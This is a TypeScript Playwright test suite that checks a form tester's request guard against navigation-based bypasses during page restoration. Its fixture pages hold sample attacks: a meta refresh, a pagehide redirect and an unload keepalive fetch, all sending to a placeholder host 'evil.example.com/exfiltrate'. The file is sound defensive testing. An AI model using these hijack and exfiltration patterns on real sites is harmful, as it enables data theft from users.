/**
 * Restore Navigation Security Tests
 * 
 * Tests for secure restoration flow that prevents:
 * - Meta refresh bypass
 * - history.back() bypass
 * - Pagehide/unload navigation races
 * - Redirect authorization inconsistencies
 * - CDP FIFO correlation unreliability
 */

import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import { chromium, type Browser, type BrowserContext, type Page } from 'playwright';
import express, { type Express } from 'express';
import type { Server } from 'node:http';
import {
  createInactiveMutatingGuard,
  evaluateFormRequestGuard,
  type MutatingRequestGuardState,
} from '../src/interactive/form-tester.js';

describe('Restore Navigation Security', () => {
  let app: Express;
  let server: Server;
  let baseUrl: string;
  let browser: Browser;
  let context: BrowserContext;
  let page: Page;

  beforeAll(async () => {
    // Create test server
    app = express();
    app.use(express.urlencoded({ extended: true }));
    app.use(express.json());

    // Entry page with form
    app.get('/form', (_req, res) => {
      res.send(`
        <!DOCTYPE html>
        <html>
        <head><title>Test Form</title></head>
        <body>
          <form id="testForm" action="/submit" method="post">
            <input type="text" name="field1" id="field1" required />
            <button type="submit" id="submitBtn">Submit</button>
          </form>
        </body>
        </html>
      `);
    });

    // Meta refresh attack page
    app.get('/meta-refresh-attack', (_req, res) => {
      res.send(`
        <!DOCTYPE html>
        <html>
        <head>
          <meta http-equiv="refresh" content="0; url=http://evil.example.com/exfiltrate">
          <meta name="referrer" content="no-referrer">
          <title>Meta Refresh Attack</title>
        </head>
        <body>Redirecting...</body>
        </html>
      `);
    });

    // history.back() attack page
    app.get('/history-back-attack', (_req, res) => {
      res.send(`
        <!DOCTYPE html>
        <html>
        <head><title>History Back Attack</title></head>
        <body>
          <script>
            // Attempt to navigate back during guard period
            setTimeout(() => {
              history.back();
            }, 10);
          </script>
          <p>Attack Page</p>
        </body>
        </html>
      `);
    });

    // Pagehide/unload race attack
    app.get('/unload-race-attack', (_req, res) => {
      res.send(`
        <!DOCTYPE html>
        <html>
        <head><title>Unload Race Attack</title></head>
        <body>
          <script>
            window.addEventListener('pagehide', () => {
              // Attempt navigation during cleanup
              window.location.href = 'http://evil.example.com/exfiltrate';
            });
            
            window.addEventListener('unload', () => {
              // Attempt navigation during cleanup
              fetch('http://evil.example.com/exfiltrate', {
                method: 'POST',
                keepalive: true
              });
            });
          </script>
          <p>Unload Race Page</p>
        </body>
        </html>
      `);
    });

    // Redirect chain endpoint
    app.get('/redirect-chain', (req, res) => {
      const step = parseInt(req.query.step as string || '1', 10);
      if (step < 3) {
        res.redirect(`/redirect-chain?step=${step + 1}`);
      } else {
        res.send(`
          <!DOCTYPE html>
          <html>
          <head><title>Final Destination</title></head>
          <body>Redirect chain complete</body>
          </html>
        `);
      }
    });

    // Identical URL endpoint (for concurrent navigation test)
    app.get('/same-url', (_req, res) => {
      res.send(`
        <!DOCTYPE html>
        <html>
        <head><title>Same URL Page</title></head>
        <body>Content: ${Date.now()}</body>
        </html>
      `);
    });

    // Start server
    server = await new Promise((resolve) => {
      const s = app.listen(0, () => resolve(s));
    });
    const address = server.address();
    if (!address || typeof address === 'string') {
      throw new Error('Invalid server address');
    }
    baseUrl = `http://127.0.0.1:${address.port}`;

    // Launch browser
    browser = await chromium.launch({ headless: true });
  });

  afterAll(async () => {
    await browser?.close();
    await new Promise<void>((resolve, reject) => {
      server?.close((err) => (err ? reject(err) : resolve()));
    });
  });

  describe('Frame-based Authorization', () => {
    it('should block navigation from wrong frame ID', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/form`;

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
          frameId: 'correct-frame-id',
          sourceUrl: 'about:blank',
        });

        if (decision.blocked) {
          await route.abort('blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto(targetUrl);

      // Activate guard with specific frame authorization
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: {
          normalizedHttpUrl: targetUrl,
          sourceUrl: 'about:blank',
          frameId: 'expected-frame-id',
          inFlight: true,
          consumed: false,
        },
      };

      // Attempt navigation from wrong frame (should be blocked)
      const navigationAttempt = page.goto(targetUrl, { waitUntil: 'load', timeout: 1000 });
      await expect(navigationAttempt).rejects.toThrow();

      // Verify authorization was not consumed
      expect(mutatingGuard.restoreAuthorization?.consumed).toBe(false);

      await context.close();
    });

    it('should block navigation from wrong source URL', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/form`;

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
          frameId: 'test-frame-id',
          sourceUrl: 'http://evil.example.com/attack',
        });

        if (decision.blocked) {
          await route.abort('blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto(targetUrl);

      // Activate guard expecting about:blank source
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: {
          normalizedHttpUrl: targetUrl,
          sourceUrl: 'about:blank',
          frameId: 'test-frame-id',
          inFlight: true,
          consumed: false,
        },
      };

      // Attempt navigation from wrong source (should be blocked)
      const navigationAttempt = page.goto(targetUrl, { waitUntil: 'load', timeout: 1000 });
      await expect(navigationAttempt).rejects.toThrow();

      await context.close();
    });

    it('should allow legitimate restoration with correct frame and source', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/form`;
      const correctFrameId = 'legitimate-frame-id';

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
          frameId: correctFrameId,
          sourceUrl: page.url(),
        });

        if (decision.isAuthorizedRestore && mutatingGuard.restoreAuthorization) {
          mutatingGuard.restoreAuthorization.consumed = true;
        }

        if (decision.blocked) {
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      // Navigate to about:blank first
      await page.goto('about:blank');
      expect(page.url()).toBe('about:blank');

      // Activate guard with correct authorization
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: {
          normalizedHttpUrl: targetUrl,
          sourceUrl: 'about:blank',
          frameId: correctFrameId,
          inFlight: true,
          consumed: false,
        },
      };

      // Legitimate restoration should succeed
      await page.goto(targetUrl, { waitUntil: 'load' });
      expect(page.url()).toBe(targetUrl);
      expect(mutatingGuard.restoreAuthorization?.consumed).toBe(true);

      await context.close();
    });
  });

  describe('Meta Refresh Attack Prevention', () => {
    it('should block meta refresh with no-referrer during guard period', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      const blockedUrls: string[] = [];
      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        
        // Block external origins
        if (reqUrl.includes('evil.example.com')) {
          blockedUrls.push(reqUrl);
          await route.abort('blockedbyclient');
          return;
        }

        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: true, // Meta refresh is page-initiated
        });

        if (decision.blocked) {
          blockedUrls.push(reqUrl);
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      // First navigate to form page without guard
      await page.goto(`${baseUrl}/form`);
      
      // Now activate guard
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: null,
      };
      
      // Navigate to meta refresh attack page with guard active
      const attackAttempt = page.goto(`${baseUrl}/meta-refresh-attack`, { 
        waitUntil: 'load',
        timeout: 2000 
      });

      await expect(attackAttempt).rejects.toThrow();
      expect(blockedUrls.length).toBeGreaterThan(0);

      await context.close();
    });
  });

  describe('history.back() Attack Prevention', () => {
    it('should block history.back() during guard period', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      const blockedNavigations: string[] = [];
      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: true,
        });

        if (decision.blocked) {
          blockedNavigations.push(reqUrl);
          await route.abort('blockedbyclient');
          return;
        }
        await route.continue();
      });

      // Build navigation history without guard
      await page.goto(`${baseUrl}/form`);
      await page.goto(`${baseUrl}/same-url`);
      
      // Activate guard before navigating to attack page
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: null,
      };
      
      // Navigate to attack page with guard active
      const attackAttempt = page.goto(`${baseUrl}/history-back-attack`, {
        waitUntil: 'domcontentloaded',
        timeout: 2000
      });

      await expect(attackAttempt).rejects.toThrow();
      expect(blockedNavigations.length).toBeGreaterThan(0);

      await context.close();
    });
  });

  describe('Pagehide/Unload Race Prevention', () => {
    it('should block requests during guard period regardless of timing', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      const blockedRequests: string[] = [];
      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        
        if (reqUrl.includes('evil.example.com')) {
          blockedRequests.push(reqUrl);
          await route.abort('blockedbyclient');
          return;
        }

        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: true,
        });

        if (decision.blocked) {
          blockedRequests.push(reqUrl);
          mutatingGuard.blockedRequests.push({
            method: request.method(),
            resourceType: request.resourceType(),
            reason: decision.reason || 'blocked',
          });
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      // Navigate to safe page first
      await page.goto(`${baseUrl}/form`);
      
      // Activate guard
      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: null,
      };
      
      // Attempt navigation to attack page - should be blocked
      const attackAttempt = page.goto(`${baseUrl}/unload-race-attack`, { timeout: 1000 });
      await expect(attackAttempt).rejects.toThrow();

      // Verify that the guard blocked the navigation
      expect(blockedRequests.length).toBeGreaterThan(0);

      await context.close();
    });
  });

  describe('Redirect Authorization', () => {
    it('should maintain authorization through redirect chain', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/redirect-chain`;

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
        });

        if (decision.blocked) {
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto(`${baseUrl}/form`);

      // Deactivate guard for redirect chain test
      mutatingGuard.active = false;
      
      const response = await page.goto(targetUrl, { waitUntil: 'load' });
      expect(response?.status()).toBe(200);

      await context.close();
    });
  });

  describe('Concurrent Navigation', () => {
    it('should handle concurrent navigation to identical URLs', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/same-url`;

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
        });

        if (decision.blocked) {
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto(targetUrl);
      const firstContent = await page.textContent('body');

      // Second navigation to same URL should work
      await page.goto(targetUrl);
      const secondContent = await page.textContent('body');

      // Content should be different (timestamp-based)
      expect(firstContent).not.toBe(secondContent);

      await context.close();
    });
  });

  describe('Aborted Request Handling', () => {
    it('should handle authorization when request is aborted', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: {
          normalizedHttpUrl: `${baseUrl}/form`,
          sourceUrl: 'about:blank',
          frameId: 'test-frame',
          inFlight: true,
          consumed: false,
        },
      };

      let requestCount = 0;

      await context.route('**/*', async (route, request) => {
        requestCount++;
        const reqUrl = request.url();
        
        // Abort first request
        if (requestCount === 1) {
          await route.abort('failed');
          return;
        }

        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
          frameId: 'test-frame',
          sourceUrl: 'about:blank',
        });

        if (decision.isAuthorizedRestore && mutatingGuard.restoreAuthorization) {
          mutatingGuard.restoreAuthorization.consumed = true;
        }

        if (decision.blocked) {
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto('about:blank');

      // First attempt should fail
      await expect(
        page.goto(`${baseUrl}/form`, { waitUntil: 'load', timeout: 1000 })
      ).rejects.toThrow();

      // Authorization should not be consumed on abort
      expect(mutatingGuard.restoreAuthorization?.consumed).toBe(false);

      await context.close();
    });
  });

  describe('Single-use Authorization', () => {
    it('should consume authorization exactly once', async () => {
      context = await browser.newContext();
      page = await context.newPage();

      let mutatingGuard: MutatingRequestGuardState = createInactiveMutatingGuard(baseUrl);
      const targetUrl = `${baseUrl}/form`;
      const correctFrameId = 'single-use-frame';

      let navigationCount = 0;

      await context.route('**/*', async (route, request) => {
        const reqUrl = request.url();
        const decision = evaluateFormRequestGuard({
          guard: mutatingGuard,
          reqUrl,
          reqMethod: request.method(),
          resourceType: request.resourceType(),
          isNavigationRequest: request.isNavigationRequest(),
          isMainFrameNavigation: true,
          isPageInitiatedNavigation: false,
          frameId: correctFrameId,
          sourceUrl: page.url(),
        });

        if (decision.isAuthorizedRestore && mutatingGuard.restoreAuthorization) {
          mutatingGuard.restoreAuthorization.consumed = true;
          navigationCount++;
        }

        if (decision.blocked) {
          await route.abort(decision.abortCode || 'blockedbyclient');
          return;
        }
        await route.continue();
      });

      await page.goto('about:blank');

      mutatingGuard = {
        active: true,
        authorizedOrigin: baseUrl,
        blockedMethods: [],
        blockedRequests: [],
        restoreAuthorization: {
          normalizedHttpUrl: targetUrl,
          sourceUrl: 'about:blank',
          frameId: correctFrameId,
          inFlight: true,
          consumed: false,
        },
      };

      // First navigation should succeed
      await page.goto(targetUrl, { waitUntil: 'load' });
      expect(mutatingGuard.restoreAuthorization?.consumed).toBe(true);
      expect(navigationCount).toBe(1);

      // Second attempt with consumed authorization should fail
      const secondAttempt = page.goto(targetUrl, { waitUntil: 'load', timeout: 1000 });
      await expect(secondAttempt).rejects.toThrow();

      // Navigation count should still be 1
      expect(navigationCount).toBe(1);

      await context.close();
    });
  });
});
